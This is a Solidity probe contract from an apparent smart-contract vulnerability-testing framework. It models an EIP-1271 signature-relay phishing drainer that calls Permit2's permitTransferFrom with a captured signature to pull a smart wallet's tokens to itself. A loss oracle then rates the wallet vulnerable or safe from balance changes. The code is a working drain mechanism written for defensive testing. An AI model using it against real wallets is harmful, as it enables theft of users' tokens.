// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IProbe} from "../core/IProbe.sol";

/// @dev Minimal self-contained view of the Permit2 SignatureTransfer ABI this probe calls. Field
///      layout matches canonical Uniswap Permit2 exactly; the probe stays generic over any
///      Permit2-ABI verifier and never links the vendored Permit2 sources.
interface IPermit2SignatureTransfer {
    struct TokenPermissions {
        address token;
        uint256 amount;
    }

    struct PermitTransferFrom {
        TokenPermissions permitted;
        uint256 nonce;
        uint256 deadline;
    }

    struct SignatureTransferDetails {
        address to;
        uint256 requestedAmount;
    }

    function permitTransferFrom(
        PermitTransferFrom memory permit,
        SignatureTransferDetails calldata transferDetails,
        address owner,
        bytes calldata signature
    ) external;
}

interface IERC20Bal1271 {
    function balanceOf(address) external view returns (uint256);
}

/// @title Erc1271RelayProbe - relay a smart-wallet (EIP-1271) signature through a Permit2 approval
/// @notice A2 (signature class), EIP-1271 CONTRACT-OWNER path. The ERC-2612 and Permit2 EOA probes
///         model victims whose signature is checked with `ecrecover`. This probe models the other
///         half of the class: the victim is a SMART-CONTRACT wallet (account abstraction / Safe-style
///         / AA-4337 account), so its "approval signature" is not an ECDSA `(v,r,s)` recovered to a
///         key - it is an opaque blob the verifier hands to the wallet's `isValidSignature(hash, sig)`
///         (EIP-1271). Whether that blob authorizes anything is entirely the wallet's decision.
///
///         On-chain flow routed through: canonical Permit2 SignatureTransfer. When the `owner` of a
///         `permitTransferFrom` has code, Permit2's SignatureVerification takes the EIP-1271 branch -
///         it calls `owner.isValidSignature(digest, signature)` and proceeds iff the wallet returns
///         the 0x1626ba7e magic value (see fixtures/permit/vendor/permit2 SignatureVerification.sol).
///         So a single relayed call pulls the wallet's tokens straight to the drainer the moment the
///         wallet rubber-stamps the drainer-named permit. This is the canonical real flow that sends
///         an approval through a contract wallet's 1271 check; no bespoke verifier is invented.
///
///         Fitting boundary (anti-tautology): parameterized ONLY by what an attacker holds off-chain
///         - the Permit2 address, token, amount, nonce, deadline, and the captured `signature` blob
///         (the drainer's own, naming THIS probe as recipient). It carries no victim-internal secret,
///         no victim address list, and names no sink. The verdict is NOT this probe's word: the loss
///         oracle (ProbixBase.runBatteryWatched) decides VULNERABLE purely from measured balances -
///         the wallet lost tokens this probe gained.
///
///         MUST NOT revert on a blocked attempt (IProbe contract): a correct 1271 wallet returns a
///         non-magic value, Permit2 reverts InvalidContractSignature, this probe swallows it and
///         returns drained=false, the oracle sees no gain -> SAFE, zero false positives.
contract Erc1271RelayProbe is IProbe {
    /// @dev the captured artifact a 1271-phishing drainer relays (immutable: a probe cannot change
    ///      it mid-attempt). `sig` is an opaque EIP-1271 signature blob, not an ECDSA (v,r,s).
    address public immutable permit2;
    address public immutable token;
    uint256 public immutable amount;
    uint256 public immutable nonce;
    uint256 public immutable deadline;
    bytes internal sig;

    constructor(address permit2_, address token_, uint256 amount_, uint256 nonce_, uint256 deadline_, bytes memory sig_)
    {
        permit2 = permit2_;
        token = token_;
        amount = amount_;
        nonce = nonce_;
        deadline = deadline_;
        sig = sig_;
    }

    function id() external pure returns (string memory) {
        return "permit.erc1271-relay";
    }

    /// @inheritdoc IProbe
    function attempt(address subject) external returns (bool drained) {
        uint256 beforeSelf = IERC20Bal1271(token).balanceOf(address(this));
        IPermit2SignatureTransfer.PermitTransferFrom memory p = IPermit2SignatureTransfer.PermitTransferFrom({
            permitted: IPermit2SignatureTransfer.TokenPermissions({token: token, amount: amount}),
            nonce: nonce,
            deadline: deadline
        });
        IPermit2SignatureTransfer.SignatureTransferDetails memory d =
            IPermit2SignatureTransfer.SignatureTransferDetails({to: address(this), requestedAmount: amount});
        // `subject` is a contract wallet: Permit2 verifies via subject.isValidSignature(digest, sig).
        // A correct wallet rejects -> Permit2 reverts -> swallowed; the oracle sees no movement.
        try IPermit2SignatureTransfer(permit2).permitTransferFrom(p, d, subject, sig) {} catch {}
        drained = IERC20Bal1271(token).balanceOf(address(this)) > beforeSelf;
    }
}
